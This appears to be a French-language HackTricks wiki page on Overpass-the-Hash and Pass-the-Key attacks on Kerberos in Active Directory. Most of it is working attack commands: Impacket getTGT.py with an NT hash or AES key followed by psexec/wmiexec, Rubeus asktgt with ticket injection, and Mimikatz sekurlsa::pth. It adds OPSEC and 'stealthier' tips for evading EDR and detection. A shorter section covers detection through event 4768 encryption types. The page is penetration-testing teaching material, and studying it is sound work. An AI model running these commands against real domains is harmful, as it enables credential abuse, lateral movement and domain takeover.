# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>Overpass-the-Hash/Pass-the-Key

{{#include ../../banners/hacktricks-training.md}}


## Overpass-the-Hash/Pass-the-Key (PTK)

L’attaque **Overpass-the-Hash/Pass-the-Key (PTK)** est conçue pour les environnements où le protocole NTLM traditionnel est restreint et où l’authentification Kerberos est privilégiée. Cette attaque exploite le hachage NTLM ou les clés AES d’un utilisateur pour demander des tickets Kerberos et permettre ainsi un accès non autorisé aux ressources du réseau.

À proprement parler :

- **Overpass-the-Hash** désigne généralement la conversion du **hachage NT** en TGT Kerberos au moyen de la clé Kerberos **RC4-HMAC** .
- **Pass-the-Key** est la variante plus générique : vous disposez déjà d’une clé Kerberos, telle que **AES128/AES256** , et demandez directement un TGT avec celle-ci.

Cette différence est importante dans les environnements renforcés : si **RC4 est désactivé** ou n’est plus pris en charge par le KDC, le **hachage NT ne suffit pas à lui seul** et vous avez besoin d’une **clé AES** (ou du mot de passe en clair pour la dériver).

Pour exécuter cette attaque, la première étape consiste à obtenir le hachage NTLM ou le mot de passe du compte de l’utilisateur ciblé. Une fois ces informations obtenues, il est possible de récupérer un Ticket Granting Ticket (TGT) pour le compte et ainsi d’accéder aux services ou aux machines auxquels l’utilisateur a accès.

Le processus peut être lancé avec les commandes suivantes :<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

Pour les cas où AES256 est nécessaire, l’option `-aesKey [AES key]` peut être utilisée :<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py` prend également en charge la demande d’un **ticket de service directement via une requête AS-REQ** avec `-service <SPN>`, ce qui peut être utile si vous souhaitez obtenir un ticket pour un SPN précis sans requête TGS-REQ supplémentaire :

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

En outre, le ticket obtenu peut être utilisé avec différents outils, notamment `smbexec.py` ou `wmiexec.py`, ce qui élargit la portée de l’attaque.

Les problèmes tels que _PyAsn1Error_ ou _KDC cannot find the name_ sont généralement résolus en mettant à jour la bibliothèque Impacket ou en utilisant le nom d’hôte plutôt que l’adresse IP, afin d’assurer la compatibilité avec le KDC Kerberos.

Une autre séquence de commandes, utilisant Rubeus.exe, illustre un autre aspect de cette technique :<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

Cette méthode reprend l’approche **Pass-the-Key** , en mettant l’accent sur la prise de contrôle du ticket et son utilisation directe à des fins d’authentification. En pratique :

- `Rubeus asktgt` envoie lui-même la **requête/réponse AS-REQ/AS-REP Kerberos brutes** et n’a **pas** besoin de droits administrateur, sauf si vous souhaitez cibler une autre session d’ouverture de session avec `/luid` ou en créer une distincte avec `/createnetonly`.<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` injecte les informations d’identification dans une session d’ouverture de session et **interagit donc avec LSASS**, ce qui nécessite généralement des droits d’administrateur local ou `SYSTEM` et génère davantage de traces du point de vue de l’EDR.

Exemples avec Mimikatz :

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

Pour respecter les exigences de sécurité opérationnelle et utiliser AES256, vous pouvez appliquer la commande suivante :

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` est pertinent, car le trafic généré par Rubeus diffère légèrement de celui de Kerberos natif de Windows. Notez également que `/opsec` est destiné au trafic **AES256** ; son utilisation avec RC4 nécessite généralement `/force`, ce qui va à l’encontre de l’objectif recherché, car **la présence de RC4 dans les domaines modernes constitue en soi un signal fort**.

## <span class="translation-source-anchor" id="detection-notes"></span>Notes de détection

Chaque demande de TGT génère un **événement `4768`** sur le contrôleur de domaine. Dans les versions actuelles de Windows, cet événement contient des champs plus utiles que ne le mentionnent les anciens articles :

- `TicketEncryptionType` indique le type de chiffrement utilisé pour le TGT délivré. Les valeurs typiques sont `0x17` pour **RC4-HMAC**, `0x11` pour **AES128** et `0x12` pour **AES256**.<sup>[[3]](#references)</sup>
- Les événements mis à jour exposent également `SessionKeyEncryptionType`, `PreAuthEncryptionType` et les types de chiffrement annoncés par le client, ce qui aide à distinguer une **dépendance réelle à RC4** de paramètres par défaut hérités trompeurs.
- La présence de `0x17` dans un environnement moderne indique clairement que le compte, l’hôte ou le mécanisme de repli du KDC autorise encore RC4 et facilite donc l’Over-Pass-the-Hash basé sur le hachage NT.

Depuis les mises à jour de renforcement de Kerberos de novembre 2022, Microsoft réduit progressivement le recours à RC4 par défaut. Les recommandations actuellement publiées préconisent de **supprimer RC4 comme type de chiffrement supposé par défaut pour les contrôleurs de domaine AD d’ici la fin du deuxième trimestre 2026**. Du point de vue offensif, cela signifie que le **Pass-the-Key avec AES** devient de plus en plus la méthode fiable, tandis que l’**OpTH classique reposant uniquement sur le hachage NT** continuera d’échouer plus souvent dans les environnements renforcés.<sup>[[3]](#references)</sup>

Pour en savoir plus sur les types de chiffrement Kerberos et les comportements associés à l’émission des tickets, consultez :

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>Version plus discrète

> [!WARNING]
> Chaque session d’ouverture de session ne peut avoir qu’un seul TGT actif à la fois ; soyez donc prudent.

1. Créez une nouvelle session d’ouverture de session avec **`make_token`** de Cobalt Strike.
2. Utilisez ensuite Rubeus pour générer un TGT pour la nouvelle session d’ouverture de session sans affecter la session existante.

Vous pouvez obtenir une isolation similaire avec Rubeus lui-même, au moyen d’une session sacrifiable de **type d’ouverture de session 9** :

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

Cela évite de remplacer le TGT de la session actuelle et est généralement plus sûr que d’importer le ticket dans votre session d’ouverture de session existante.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Tarlogic - Kerberos (II) : comment attaquer Kerberos ?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (dépôt GitHub)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Détecter et corriger l’utilisation de RC4 dans Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

